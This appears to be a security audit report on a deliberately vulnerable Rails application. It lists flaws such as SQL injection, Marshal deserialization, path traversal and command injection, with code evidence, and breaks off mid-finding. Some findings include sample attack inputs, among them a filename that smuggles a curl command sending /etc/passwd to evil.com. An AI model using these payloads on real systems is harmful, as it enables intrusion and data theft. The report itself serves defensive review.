
## Dockerfile

### [MEDIUM] No non-root user configured in container

- **File**: `Dockerfile:1-9`
- **CWE**: CWE-250
- **Evidence**:
```dockerfile
FROM --platform=linux/amd64 ruby:3.4.1
RUN apt-get update -qq && apt-get install -y build-essential libpq-dev nodejs
RUN mkdir /myapp
WORKDIR /myapp
ADD Gemfile /myapp/Gemfile
ADD Gemfile.lock /myapp/Gemfile.lock
RUN gem install bundler
RUN bundle install
ADD . /myapp
```
- **Explanation**: The container runs all processes as root (the default). If an attacker exploits a vulnerability in the application (e.g., RCE via a Rails deserialization or template injection bug), they gain root privileges inside the container. Combined with a container escape (kernel vulnerability, misconfigured volume mounts, or capabilities), this leads to full host compromise. Best practice is to create and switch to a dedicated non-root user (e.g., `RUN useradd -m appuser && USER appuser`).

## app/controllers/admin_controller.rb

### [CRITICAL] Mass Assignment via `to_unsafe_h` bypasses Strong Parameters

- **File**: `app/controllers/admin_controller.rb:39`
- **CWE**: CWE-915
- **Evidence**:
```ruby
user_params = params[:user].to_unsafe_h if params[:user].respond_to?(:to_unsafe_h)
user_params ||= params[:user]

# Filter out password fields if blank to avoid validation errors
filtered_params = user_params.reject { |k, v| (k == "password" || k == "password_confirmation") && v.blank? }

user.update(filtered_params)
```
- **Explanation**: The `update_user` action explicitly calls `to_unsafe_h` to convert the permitted-parameters wrapper into a plain hash, completely bypassing Rails' strong parameters protection. An attacker can supply **any** User model attribute in the `params[:user]` payload—including `admin: true`, `role: "superadmin"`, or any other sensitive column—escalating privileges or modifying protected fields. The only filtering applied is removing blank password fields; no attribute allowlist is enforced.

---

### [CRITICAL] Broken Access Control — `get_user` skips admin authorization check

- **File**: `app/controllers/admin_controller.rb:3`
- **CWE**: CWE-862
- **Evidence**:
```ruby
before_action :administrative, if: :admin_param, except: [:get_user]
```
```ruby
def admin_param
  params[:admin_id] != "1"
end
```
- **Explanation**: The `administrative` authorization filter is skipped for `get_user` via the `except:` clause. Additionally, `admin_param` returns `false` when `params[:admin_id]` equals `"1"`, which disables the admin check for **any** action when that parameter is supplied. An unauthenticated or non-admin user can call `get_user` with any `admin_id` to enumerate user details (admin status, etc.), and can call other actions by simply passing `admin_id=1` to bypass the `administrative` check entirely.

---

### [HIGH] SQL Injection via unsanitized `params[:ip]` passed to model scope

- **File**: `app/controllers/admin_controller.rb:17`
- **CWE**: CWE-89
- **Evidence**:
```ruby
if params[:ip]
  @analytics = Analytics.hits_by_ip(params[:ip], fields)
```
- **Explanation**: The raw `params[:ip]` value is forwarded directly to `Analytics.hits_by_ip`. If the model method interpolates this value into a SQL string (e.g., `where("ip = '#{ip}'")` or `group(ip)`), an attacker can inject arbitrary SQL. Even if the method uses `where(ip: ...)`, the `fields` variable (derived from user-controlled `params[:field]` keys) is also passed and may be interpolated into a `SELECT` clause, enabling injection through crafted field names.

---

### [MEDIUM] Insecure Direct Object Reference (IDOR) in `get_user`

- **File**: `app/controllers/admin_controller.rb:28`
- **CWE**: CWE-639
- **Evidence**:
```ruby
def get_user
  @user = User.find_by_id(params[:admin_id].to_s)
  arr = ["true", "false"]
  @admin_select = @user.admin ? arr : arr.reverse
end
```
- **Explanation**: The `get_user` action looks up any user by the `admin_id` parameter with no authorization check (the `administrative` filter is explicitly excluded). Any user—authenticated or not—can enumerate all users by iterating `admin_id` values and learn each user's admin status, enabling targeted privilege-escalation attacks.

## app/controllers/api/v1/mobile_controller.rb

### [CRITICAL] Unauthenticated Arbitrary Model Access via `constantize`

- **File**: `app/controllers/api/v1/mobile_controller.rb:10` and `:17`
- **CWE**: CWE-915 (Improperly Controlled Modification of Dynamically-Determined Object Attributes) / CWE-284 (Improper Access Control)
- **Evidence**:
```ruby
# Line 3: Authentication is skipped entirely
skip_before_action :authenticated

# Lines 9-11 (show action)
if params[:class]
  model = params[:class].classify.constantize
  respond_with model.find(params[:id]).to_json
end

# Lines 16-18 (index action)
if params[:class]
  model = params[:class].classify.constantize
  respond_with model.all.to_json
end
```
- **Explanation**: The controller skips authentication (`skip_before_action :authenticated`) and then takes the user-supplied `params[:class]` parameter, converts it to a class name via `.classify.constantize`, and calls `.find` or `.all` on it — with **no allowlist or restriction** on which models can be accessed. An attacker can enumerate and dump **any model in the application**, including sensitive ones like `User`, `Admin`, `Credential`, `ApiKey`, etc., without any authentication. For example:

  ```
  GET /api/v1/mobile?class=user
  GET /api/v1/mobile?class=credential&class=user&id=1
  ```

  This exposes all records and all attributes (via `.to_json`) of any model, leading to full data breach. Additionally, calling `.constantize` on arbitrary strings can cause unexpected errors or, in some Ruby/Rails configurations, lead to further exploitation.

---

### [HIGH] Unauthenticated Access to Sensitive API Endpoints

- **File**: `app/controllers/api/v1/mobile_controller.rb:3`
- **CWE**: CWE-306 (Missing Authentication for Critical Function)
- **Evidence**:
```ruby
skip_before_action :authenticated
```
- **Explanation**: The `authenticated` before-action is explicitly skipped, making all actions in this controller accessible to unauthenticated users. Combined with the `constantize` vulnerability above, this allows any anonymous user to read arbitrary model data. The `mobile_request?` check (line 4) only verifies the User-Agent string or a session parameter — both trivially spoofable by an attacker — and does not provide any real access control.

---

### [MEDIUM] Mass Assignment / Sensitive Data Exposure via Unrestricted `.to_json`

- **File**: `app/controllers/api/v1/mobile_controller.rb:11` and `:18`
- **CWE**: CWE-200 (Exposure of Sensitive Information to an Unauthorized Actor)
- **Evidence**:
```ruby
respond_with model.find(params[:id]).to_json
# ...
respond_with model.all.to_json
```
- **Explanation**: Calling `.to_json` on ActiveRecord models serializes **all attributes** by default (unless explicitly restricted via `serializable_hash` options or `attributes` overrides in the model). This means password hashes, API keys, tokens, PII, and other sensitive fields are exposed in the JSON response. Combined with the unauthenticated arbitrary model access, this allows full exfiltration of sensitive database contents.

## app/controllers/application_controller.rb

### [CRITICAL] CSRF Protection Disabled
- **File**: `app/controllers/application_controller.rb:9`
- **CWE**: CWE-352
- **Evidence**:
```ruby
#protect_from_forgery with: :exception
```
- **Explanation**: The `protect_from_forgery` call is commented out, disabling Cross-Site Request Forgery protection entirely. An attacker can craft a malicious page that, when visited by an authenticated user, performs state-changing actions (e.g., changing settings, creating/deleting records) on their behalf without their knowledge or consent, since the browser will automatically include session cookies with the forged request.

---

### [HIGH] Open Redirect via Unvalidated `request.fullpath`
- **File**: `app/controllers/application_controller.rb:26`
- **CWE**: CWE-601
- **Evidence**:
```ruby
def authenticated
   path = request.fullpath.present? ? root_url(url: request.fullpath) : root_url
   redirect_to path and reset_session if !current_user
end
```
- **Explanation**: The `request.fullpath` value is passed into `root_url(url:)` and used as a redirect target. If the `url` parameter is incorporated into the generated URL (e.g., as a query parameter that is later used for redirection), or if the method behaves unexpectedly with crafted input, an attacker can redirect users to a malicious site after they authenticate. This can be used to phish credentials or deliver malware.

---

### [HIGH] Host Header Injection in Mailer Configuration
- **File**: `app/controllers/application_controller.rb:14-15`
- **CWE**: CWE-346
- **Evidence**:
```ruby
def mailer_options
  ActionMailer::Base.default_url_options[:protocol] = request.protocol
  ActionMailer::Base.default_url_options[:host]     = request.host_with_port
end
```
- **Explanation**: The `Host` header from the incoming request is used directly to configure URL generation for outgoing emails. An attacker can send a request with a spoofed `Host` header (e.g., `evil.com`), causing all subsequent password-reset or confirmation emails to contain links pointing to the attacker's domain. This enables credential theft via phishing.

---

### [MEDIUM] Authentication Token Exposure via Cookie Without Security Flags
- **File**: `app/controllers/application_controller.rb:20`
- **CWE**: CWE-1004
- **Evidence**:
```ruby
User.find_by(auth_token: cookies[:auth_token].to_s) ||
```
- **Explanation**: The application relies on a custom `auth_token` stored in a cookie for authentication. There is no evidence of `HttpOnly`, `Secure`, or `SameSite` cookie attributes being set (typically configured elsewhere, but the token is also used as a bearer credential). If the cookie lacks `HttpOnly`, it is accessible to JavaScript, making it stealable via XSS. If it lacks `Secure`, it can be intercepted over HTTP. Additionally, the token appears to be a persistent, non-expiring credential (no rotation or expiry logic visible), increasing the window for abuse if compromised.

---

### [MEDIUM] Stored XSS via Unsanitized `sanitize_font` Helper
- **File**: `app/controllers/application_controller.rb:58-60`
- **CWE**: CWE-79
- **Evidence**:
```ruby
def sanitize_font(css)
  css
end
```
- **Explanation**: The `sanitize_font` helper method is exposed as a `helper_method` (line 4) and performs no sanitization—it returns the input CSS string verbatim. If this value is rendered in a view (e.g., inside a `<style>` tag or `style` attribute) and originates from user input, an attacker can inject arbitrary JavaScript via CSS expressions, `url(javascript:...)`, or other vector, resulting in stored or reflected XSS.

---

### [LOW] Sensitive Data Logged Without Filtering
- **File**: `app/controllers/application_controller.rb:55`
- **CWE**: CWE-532
- **Evidence**:
```ruby
def create_analytic
  Analytics.create({ ip_address: request.remote_ip, referrer: request.referrer, user_agent: request.user_agent})
end
```
- **Explanation**: Every request creates an analytics record containing the user's IP address, referrer, and user-agent string. If the `referrer` URL contains sensitive tokens or session identifiers (common with OAuth or password-reset flows), these are persisted in the database. Combined with any SQL injection or database access vulnerability, this exposes user session data. Additionally, storing IP addresses may violate privacy regulations (GDPR) without proper consent or anonymization.

## app/controllers/benefit_forms_controller.rb

### [CRITICAL] Arbitrary Class Instantiation via `constantize` on User Input

- **File**: `app/controllers/benefit_forms_controller.rb:12`
- **CWE**: CWE-94 (Improper Control of Generation of Code / Code Injection)
- **Evidence**:
```ruby
file = params[:type].constantize.new(path)
```
- **Explanation**: The `params[:type]` value comes directly from user input and is passed to Ruby's `constantize`, which resolves any arbitrary constant in the application's namespace (or loaded gems). An attacker can supply any class name (e.g., `Kernel`, `OpenStruct`, `Net::SMTP`, or any application-internal class) and the server will instantiate it with the attacker-controlled `path` argument. This can lead to:
  - **Remote Code Execution**: If any reachable class performs dangerous operations in its constructor (e.g., `Net::SMTP.new` opening network connections, or custom classes that execute commands).
  - **Information Disclosure**: Instantiating classes that expose internal state or file system contents.
  - **Denial of Service**: Instantiating resource-heavy classes.

  The attacker fully controls both the class name (`type` param) and the constructor argument (`name` param), making this a severe injection vector.

---

### [CRITICAL] Path Traversal in File Download

- **File**: `app/controllers/benefit_forms_controller.rb:11-13`
- **CWE**: CWE-22 (Path Traversal)
- **Evidence**:
```ruby
path = params[:name]
file = params[:type].constantize.new(path)
send_file file, disposition: "attachment"
```
- **Explanation**: The `params[:name]` value is used directly as a file path with no sanitization or validation. An attacker can supply a path like `../../../etc/passwd` or `../../../config/database.yml` to read arbitrary files from the server's filesystem. Combined with the `constantize` issue above, the attacker has full control over both the class and the path argument, enabling them to read any file accessible to the application process.

---

### [HIGH] Reflected Cross-Site Scripting (XSS) via File Extension in Flash Message

- **File**: `app/controllers/benefit_forms_controller.rb:40`
- **CWE**: CWE-79 (Improper Neutralization of Input During Web Page Generation)
- **Evidence**:
```ruby
flash.now[:error] = "Invalid file type. Accepted formats: PDF, DOC, DOCX, JPG, PNG. You uploaded: #{file_extension}"
```
- **Explanation**: The `file_extension` is derived from the user-supplied filename via `File.extname(file.original_filename).downcase`. While `File.extname` extracts the extension, an attacker can craft a filename such that the extension contains HTML/JavaScript (e.g., a filename like `evil.<script>alert(1)</script>.pdf` — though `File.extname` would return `.pdf` here). More reliably, if the view renders the flash message without HTML escaping (e.g., using `raw` or `html_safe`), or if the extension itself contains special characters in edge cases, this becomes exploitable. The user-controlled string is interpolated directly into a flash message that is rendered back to the user.

---

### [MEDIUM] Information Disclosure via Exception Message Leakage

- **File**: `app/controllers/benefit_forms_controller.rb:61`
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```ruby
rescue => e
  flash[:error] = "Failed to upload file: #{e.message}"
end
```
- **Explanation**: The raw exception message from any failure during file upload is displayed directly to the user. Exception messages can reveal internal file paths, database connection strings, stack trace fragments, or other sensitive implementation details that aid an attacker in further exploitation.

---

### [MEDIUM] Insecure File Storage in Public Directory

- **File**: `app/controllers/benefit_forms_controller.rb:70`
- **CWE**: CWE-549 (Missing Privilege Checks)
- **Evidence**:
```ruby
data_path = Rails.root.join("public", "data")
```
- **Explanation**: Uploaded files are stored in `public/data`, which is directly served by the web server without authentication. Any user who discovers or guesses a filename can access uploaded benefit form documents (which may contain PII/financial data) without being logged in or being the file's owner. The `download` action exists to provide controlled access, but the files are simultaneously available via direct URL (e.g., `/data/filename.pdf`).

## app/controllers/password_resets_controller.rb

### [CRITICAL] Insecure Deserialization via `Marshal.load`

- **File**: `app/controllers/password_resets_controller.rb:6`
- **CWE**: CWE-502
- **Evidence**:
```ruby
user = Marshal.load(Base64.decode64(params[:user])) unless params[:user].nil?
```
- **Explanation**: The `params[:user]` value comes directly from user-controlled input (HTTP request). An attacker can craft a malicious Base64-encoded serialized Ruby object that, when deserialized by `Marshal.load`, executes arbitrary code on the server (e.g., via `IO`, `Tempfile`, or custom `init_with`/`decode` gadget chains). This leads to full remote code execution.

---

### [CRITICAL] Predictable Password Reset Token — No Secret, No Expiry

- **File**: `app/controllers/password_resets_controller.rb:47-50`
- **CWE**: CWE-330
- **Evidence**:
```ruby
def generate_token(id, email)
  hash = Digest::MD5.hexdigest(email)
  "#{id}-#{hash}"
end
```
- **Explanation**: The reset token is simply `"{user_id}-{md5(email)}"`. There is no server-side secret (HMAC key), no randomness, and no expiration. Since a user's email address is often known or guessable (and user IDs are sequential integers), any attacker who knows a victim's email can trivially compute a valid token and reset that user's password. The token is also permanently valid.

---

### [HIGH] Stored/Reflected XSS via `html_safe` on User Input

- **File**: `app/controllers/password_resets_controller.rb:36`
- **CWE**: CWE-79
- **Evidence**:
```ruby
flash[:error] = "There was an issue sending password reset email to #{params[:email]}".html_safe unless params[:email].nil?
```
- **Explanation**: The `params[:email]` value is interpolated into a string and then marked as `html_safe`, which disables Rails' automatic HTML escaping. An attacker can supply a crafted email parameter (e.g., via a link) containing `<script>` or event-handler payloads that will execute in the victim's browser, enabling session hijacking or defacement.

---

### [MEDIUM] User Enumeration via Differential Flash Messages

- **File**: `app/controllers/password_resets_controller.rb:32-37`
- **CWE**: CWE-204
- **Evidence**:
```ruby
if @user && password_reset_mailer(@user)
  flash[:success] = "Password reset email sent to #{params[:email]}"
  redirect_to :login
else
  flash[:error] = "There was an issue sending password reset email to #{params[:email]}".html_safe unless params[:email].nil?
end
```
- **Explanation**: The application returns a success message when the email exists and an error message when it does not. An attacker can enumerate registered user email addresses by observing the different responses, facilitating targeted phishing or credential-stuffing attacks.

---

### [MEDIUM] Use of Broken Cryptographic Hash (MD5) for Token Generation

- **File**: `app/controllers/password_resets_controller.rb:48`
- **CWE**: CWE-328
- **Evidence**:
```ruby
hash = Digest::MD5.hexdigest(email)
```
- **Explanation**: MD5 is cryptographically broken and susceptible to collision attacks. Combined with the lack of a secret key (see the token predictability issue above), this makes the token generation scheme fundamentally insecure. An `HMAC-SHA256` with a server-side secret should be used instead.

## app/controllers/pay_controller.rb

### [HIGH] Insecure Direct Object Reference (IDOR) in `destroy` action
- **File**: `app/controllers/pay_controller.rb:29`
- **CWE**: CWE-639
- **Evidence**:
```ruby
  def destroy
    pay = Pay.find_by_id(params[:id])
    if pay.present? and pay.destroy
      flash[:success] = "Successfully Deleted Entry"
    else
      flash[:error] = "Unable to process that request at this time"
    end
    redirect_to user_pay_index_path
  end
```
- **Explanation**: The `destroy` action looks up a `Pay` record by the user-supplied `params[:id]` without verifying that the record belongs to the currently authenticated user (`current_user`). Any authenticated user can delete **any other user's** payment record by simply providing a different `id` value (eenumerable via sequential IDs). The fix is to scope the lookup, e.g. `current_user.pay.find_by_id(params[:id])` or `Pay.find_by_id(params[:id]).tap { |p| authorize p }`.

---

### [HIGH] Arbitrary Decryption Oracle in `decrypted_bank_acct_num`
- **File**: `app/controllers/pay_controller.rb:38`
- **CWE**: CWE-327 (broken crypto) / CWE-639
- **Evidence**:
```ruby
  def decrypted_bank_acct_num
    decrypted = Encryption.decrypt_sensitive_value(params[:value_to_decrypt])
    respond_to do |format|
      format.json { render json: {account_num: decrypted || "No Data" } }
    end
  end
```
- **Explanation**: This endpoint accepts **any** arbitrary ciphertext via `params[:value_to_decrypt]` and returns the plaintext. There is no check that the value being decrypted belongs to the current user or even to the application's data set. An attacker can use this as a **decryption oracle**—for example, to decrypt bank account numbers belonging to other users if they can obtain the ciphertext (e.g., from another API response, a database leak, or by enumerating). The endpoint should only decrypt values associated with `current_user`'s own records and should not accept raw ciphertext from user input.

---

### [MEDIUM] Missing Authorization / Ownership Check in `show` Action
- **File**: `app/controllers/pay_controller.rb:22`
- **CWE**: CWE-862
- **Evidence**:
```ruby
  def show
   respond_to do |format|
     format.json { render json: {user: current_user.pay.as_json} }
   end
  end
```
- **Explanation**: While this action uses `current_user.pay` (which is scoped), if `current_user` is `nil` (e.g., the `before_action :authenticate` filter is missing or misconfigured at the controller level), this will raise a `NoMethodError` on `nil`, potentially leaking stack-trace information in non-production environments. More critically, the `as_json` call may serialize **sensitive fields** (such as the encrypted bank account number, routing number, etc.) without any field filtering, exposing them to the client. Sensitive attributes should be explicitly excluded or a dedicated serializer should be used.

---

### [MEDIUM] Unvalidated Input Passed to Model Without Sanitization
- **File**: `app/controllers/pay_controller.rb:9`
- **CWE**: CWE-20
- **Evidence**:
```ruby
    pay = Pay.new(
      bank_account_num: params[:bank_account_num],
      bank_routing_num: params[:bank_routing_num],
      percent_of_deposit: params[:dd_percent],
      user_id: current_user.id
    )
```
- **Explanation**: Raw `params` values are passed directly into the model with no server-side validation or sanitization at the controller level. If the `Pay` model lacks strong validations (e.g., format checks on `bank_account_num`, numeric range checks on `dd_percent`), an attacker can store malformed or malicious data. For instance, `dd_percent` could be set to an arbitrary string or a value outside 0–100, leading to downstream logic errors or financial miscalculations. Strong parameters and model-level validations should be enforced.

## app/controllers/sessions_controller.rb

### [HIGH] Open Redirect via Unvalidated `url` Parameter

- **File**: `app/controllers/sessions_controller.rb:12`
- **CWE**: CWE-601
- **Evidence**:
```ruby
path = params[:url].present? ? params[:url] : home_dashboard_index_path
begin
  # Normalize the email address, why not
  user = User.authenticate(params[:email].to_s.strip.downcase, params[:password])
rescue RuntimeError => e
  # don't do ANYTHING
end

if user
  if params[:remember_me]
    cookies.permanent[:auth_token] = user.auth_token
  else
    session[:user_id] = user.id
  end
  redirect_to path
```
- **Explanation**: The `path` variable is assigned directly from the user-supplied `params[:url]` without any validation. After a successful login, the application redirects the user to this unvalidated URL. An attacker can craft a link such as `https://target.com/login?url=https://evil.com` to redirect the victim to a malicious site immediately after they authenticate. This can be leveraged for phishing attacks (the user trusts the redirect because it came from a legitimate login flow) or to steal session tokens if the attacker's site can observe the redirect chain.

---

### [MEDIUM] Authentication Token Stored in Permanent (Non-HttpOnly, Non-Secure) Cookie

- **File**: `app/controllers/sessions_controller.rb:22`
- **CWE**: CWE-1004
- **Evidence**:
```ruby
if params[:remember_me]
  cookies.permanent[:auth_token] = user.auth_token
```
- **Explanation**: The `cookies.permanent` helper in Rails creates a cookie with a long expiry but does **not** set the `HttpOnly` or `Secure` flags by default. This means: (1) the authentication token is accessible via `document.cookie`, making it stealable through any XSS vulnerability on the domain; (2) the cookie is transmitted over unencrypted HTTP connections, exposing it to network-level interception. An attacker who obtains this token gains persistent access to the victim's account.

---

### [LOW] Undefined Local Variable `e` Used Outside Rescue Scope

- **File**: `app/controllers/sessions_controller.rb:28`
- **CWE**: CWE-390
- **Evidence**:
```ruby
begin
  user = User.authenticate(params[:email].to_s.strip.downcase, params[:password])
rescue RuntimeError => e
  # don't do ANYTHING
end

if user
  ...
else
  flash[:error] = e.message
  render "sessions/new"
end
```
- **Explanation**: The variable `e` is scoped to the `rescue` block. When `User.authenticate` returns `nil` (without raising), `e` is undefined and `e.message` will raise a `NameError` (500 error). While this is primarily a bug, it can be exploited for a minor denial-of-service (repeatedly triggering the 500 error) and may leak stack-trace information if the application runs in debug mode, aiding further attacks.

## app/controllers/tutorials_controller.rb

### [HIGH] Regular Expression Denial of Service (ReDoS) in `redos_username`
- **File**: `app/controllers/tutorials_controller.rb:57`
- **CWE**: CWE-1333
- **Evidence**:
```ruby
    def redos_username
      username = params[:username]

      # EXTREMELY VULNERABLE: Nested quantifiers (a+)+
      # This is the canonical ReDoS example
      username_pattern = /^(a+)+$/

      begin
        start_time = Time.now
        is_valid = username =~ username_pattern
```
- **Explanation**: The regular expression `/^(a+)+$/` contains nested quantifiers (`(a+)+`), which is the canonical pattern for catastrophic backtracking. An attacker can supply a long string of `a` characters followed by a non-matching character (e.g., `aaaaaaaaaaaaaaaaaaaaaaaaaaaaaa!`). The regex engine will attempt exponentially many ways to partition the `a`s among the inner and outer groups before failing. Although Rails 8 sets a default `Regexp.timeout` of 1 second, an attacker can send many concurrent requests to tie up all worker threads/processes, resulting in a full Denial of Service.

### [HIGH] Regular Expression Denial of Service (ReDoS) in `redos_email`
- **File**: `app/controllers/tutorials_controller.rb:23`
- **CWE**: CWE-1333
- **Evidence**:
```ruby
    def redos_email
      email = params[:email]

      # VULNERABLE: Complex email regex with nested quantifiers
      # This pattern is susceptible to catastrophic backtracking
      email_pattern = /^([a-zA-Z0-9_\-\.]+)@((\[[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}\.)|(([a-zA-Z0-9\-]+\.)+))([a-zA-Z]{2,4}|[0-9]{1,3})(\]?)$/
```
- **Explanation**: The email validation regex contains overlapping character classes and nested quantifiers (e.g., `([a-zA-Z0-9\-]+\.)+`). A carefully crafted malicious email string (e.g., a long string of valid characters without the `@` symbol, or with a malformed domain part) can trigger catastrophic backtracking. This allows an attacker to consume excessive CPU time per request, leading to resource exhaustion and Denial of Service.

### [MEDIUM] Information Leakage via Internal Error Message
- **File**: `app/controllers/tutorials_controller.rb:189`
- **CWE**: CWE-209
- **Evidence**:
```ruby
      rescue => e
        render json: { error: e.message }, status: :internal_server_error
      end
```
- **Explanation**: The `check_dependencies` action catches all exceptions and renders the raw exception message (`e.message`) directly to the client in the JSON response. If an unexpected error occurs (e.g., a database connection failure, a missing file, or a permission error), the internal error message could reveal sensitive details about the server's file system, internal paths, database structure, or third-party service configurations, which can aid an attacker in further exploitation.

### [MEDIUM] Missing Authentication on Sensitive Endpoints
- **File**: `app/controllers/tutorials_controller.rb:4`
- **CWE**: CWE-306
- **Evidence**:
```ruby
class TutorialsController < ApplicationController
  skip_before_action :has_info
  skip_before_action :authenticated
```
- **Explanation**: The controller explicitly skips the `:authenticated` before_action, making all actions within this controller—including the resource-intensive `redos_email`, `redos_username`, and the informational `supply_chain` and `check_dependencies`—accessible to unauthenticated users. This lack of access control significantly amplifies the impact of the ReDoS vulnerabilities, as any anonymous internet user can trigger the Denial of Service conditions without needing valid credentials.

## app/controllers/users_controller.rb

### [CRITICAL] SQL Injection in User Lookup
- **File**: `app/controllers/users_controller.rb:29`
- **CWE**: CWE-89
- **Evidence**:
```ruby
user = User.where("id = '#{params[:user][:id]}'")[0]
```
- **Explanation**: The `params[:user][:id]` value is interpolated directly into a raw SQL string without sanitization or parameterization. An attacker can inject arbitrary SQL (e.g., `' OR 1=1 --`) to read, modify, or delete any data in the database, or even execute OS-level commands depending on the database configuration.

---

### [CRITICAL] Privilege Escalation via Mass Assignment
- **File**: `app/controllers/users_controller.rb:50`
- **CWE**: CWE-915
- **Evidence**:
```ruby
def user_params
  params.require(:user).permit!
end
```
- **Explanation**: The `permit!` method allows **all** attributes to be mass-assigned during user creation (`create` action). An attacker can include `admin: true` (or any other sensitive column) in the registration payload and be granted elevated privileges immediately upon account creation.

---

### [HIGH] Insecure Direct Object Reference (IDOR) — User Account Takeover
- **File**: `app/controllers/users_controller.rb:29`
- **CWE**: CWE-639
- **Evidence**:
```ruby
user = User.where("id = '#{params[:user][:id]}'")[0]

if user
  user.update(user_params_without_password)
  if params[:user][:password].present? && (params[:user][:password] == params[:user][:password_confirmation])
    user.password = params[:user][:password]
  end
```
- **Explanation**: The `update` action looks up the user by a client-supplied `params[:user][:id]` but never verifies that this ID belongs to the currently authenticated user (`current_user`). Any authenticated user can update **any other user's** profile, email, and password by simply changing the `id` parameter, leading to full account takeover.

---

### [HIGH] Privilege Escalation via Permitted `admin` Attribute
- **File**: `app/controllers/users_controller.rb:55`
- **CWE**: CWE-915
- **Evidence**:
```ruby
def user_params_without_password
  params.require(:user).permit(:email, :admin, :first_name, :last_name)
end
```
- **Explanation**: The `:admin` attribute is explicitly permitted in the update parameters. Any authenticated user can escalate their own privileges (or another user's) to admin by including `admin: true` in the update request, bypassing any intended authorization checks.

---

### [MEDIUM] Missing Authentication on Sensitive Actions
- **File**: `app/controllers/users_controller.rb:4`
- **CWE**: CWE-306
- **Evidence**:
```ruby
skip_before_action :authenticated, only: [:new, :create]
```
- **Explanation**: While skipping authentication for `new` and `create` is expected for a signup flow, the `account_settings` and `update` actions rely on the `authenticated` before-action but there is no additional authorization check (e.g., verifying the user owns the resource). Combined with the IDOR above, this means any logged-in user can modify any other account.

## app/controllers/work_info_controller.rb

### [MEDIUM] Missing Authorization / Insecure Direct Object Reference (IDOR)

- **File**: `app/controllers/work_info_controller.rb:3`
- **CWE**: CWE-862
- **Evidence**:
```ruby
def index
  @user = User.find_by(id: params[:user_id])
  if !(@user) || @user.admin
    flash[:error] = "Sorry, no user with that user id exists"
    redirect_to home_dashboard_index_path
  end
end
```
- **Explanation**: The `index` action looks up a user by the caller-supplied `params[:user_id]` but performs **no authorization check** to verify that the currently authenticated user is permitted to view that user's work information. Any authenticated user can enumerate or guess `user_id` values and access other users' work info data. Additionally, when the guard condition is *not* met (a valid, non-admin user is found), the action falls through to render the `index` view without any ownership or role-based access control, exposing potentially sensitive data to unauthorized parties.

## app/models/benefits.rb

### [CRITICAL] OS Command Injection

- **File**: `app/models/benefits.rb:15`
- **CWE**: CWE-78
- **Evidence**:
```ruby
silence_streams(STDERR) { system("cp #{full_file_name} #{data_path}/bak#{Time.zone.now.to_i}_#{file.original_filename}") }
```
- **Explanation**: The `file.original_filename` value is derived from the user-supplied upload filename and is interpolated directly into a shell command string passed to `system()`. An attacker can craft a filename containing shell metacharacters (e.g., `test.pdf; curl http://evil.com/$(cat /etc/passwd)`) to achieve arbitrary command execution on the server. The `full_file_name` variable also incorporates this tainted value via `file.original_filename` on line 6.

---

### [CRITICAL] Path Traversal via Unsanitized Filename

- **File**: `app/models/benefits.rb:6`
- **CWE**: CWE-22
- **Evidence**:
```ruby
full_file_name = "#{data_path}/#{file.original_filename}"
f = File.open(full_file_name, "wb+")
```
- **Explanation**: `file.original_filename` is taken directly from the uploaded file's metadata without any sanitization. An attacker can supply a filename containing directory traversal sequences (e.g., `../../../config/database.yml` or `../../app/models/admin.rb`) to write arbitrary files to any location on the filesystem that the application process has write access to. This can lead to remote code execution by overwriting application source files, injecting malicious code into configuration files, or planting web shells.

---

### [HIGH] Unrestricted File Upload (No Extension or Content Validation)

- **File**: `app/models/benefits.rb:4`
- **CWE**: CWE-434
- **Evidence**:
```ruby
def self.save(file, backup = false)
  data_path = Rails.root.join("public", "data")
  full_file_name = "#{data_path}/#{file.original_filename}"
  f = File.open(full_file_name, "wb+")
  f.write file.read
  f.close
```
- **Explanation**: The file is written to the `public/data` directory with no validation of file extension, MIME type, or content. Since the directory is under `public/`, the file is directly accessible via the web server. An attacker can upload a malicious file (e.g., an HTML file with embedded JavaScript for stored XSS, or a `.svg` with embedded scripts) and access it at a predictable URL. Combined with the path traversal issue, this could also be used to overwrite executable application code.

## app/models/user.rb

### [CRITICAL] Use of Broken Cryptographic Hash (MD5) for Password Storage
- **File**: `app/models/user.rb:55`
- **CWE**: CWE-327
- **Evidence**:
```ruby
    def hash_password
      if will_save_change_to_password?
        self.password = Digest::MD5.hexdigest(self.password)
      end
    end
```
- **Explanation**: The application uses MD5 to hash user passwords. MD5 is a cryptographically broken hash function that is extremely fast to compute, making it highly susceptible to brute-force and rainbow table attacks. It lacks salting, meaning identical passwords result in identical hashes. An attacker who gains read access to the database can crack these hashes almost instantly to recover plaintext passwords.

### [CRITICAL] User Enumeration via Authentication Error Handling
- **File**: `app/models/user.rb:44`
- **CWE**: CWE-204
- **Evidence**:
```ruby
    def self.authenticate(email, password)
      auth = nil
      user = find_by_email(email)
      raise "#{email} doesn't exist!" if !(user)
      if user.password == Digest::MD5.hexdigest(password)
```
- **Explanation**: The `authenticate` method raises a specific exception (`"#{email} doesn't exist!"`) when a user is not found, distinct from the error raised for an incorrect password. This allows an attacker to systematically verify which email addresses are registered in the system, facilitating targeted phishing or credential stuffing attacks.

### [HIGH] Predictable Authentication Token Generation
- **File**: `app/models/user.rb:61`
- **CWE**: CWE-330
- **Evidence**:
```ruby
    def generate_token(column)
      loop do
        self[column] = Encryption.encrypt_sensitive_value(self.id)
        break unless User.exists?(column => self[column])
      end
```
- **Explanation**: The authentication token is generated by encrypting the user's sequential ID (`self.id`). If the encryption method is deterministic (e.g., standard AES without a random IV) or if the key is compromised, an attacker can easily predict or calculate the valid token for any user ID. This leads to a complete authentication bypass.

### [MEDIUM] Weak Password Policy
- **File**: `app/models/user.rb:7`
- **CWE**: CWE-521
- **Evidence**:
```ruby
   validates :password, presence: true,
                        confirmation: true,
                        length: {within: 6..40},
```
- **Explanation**: The password validation allows passwords as short as 6 characters. This length is considered weak by modern standards (NIST SP 800-63B recommends a minimum of 8 characters) and significantly reduces the entropy, making user accounts vulnerable to brute-force attacks.

## app/models/work_info.rb

### [CRITICAL] Unauthenticated PII Decryption via `last_four` Method

- **File**: `app/models/work_info.rb:8`
- **CWE**: CWE-312 (Cleartext Storage of Sensitive Information) / CWE-200 (Exposure of Sensitive Information)
- **Evidence**:
```ruby
  # We should probably use this
  def last_four
    "***-**-" << self.decrypt_ssn[-4, 4]
  end
```
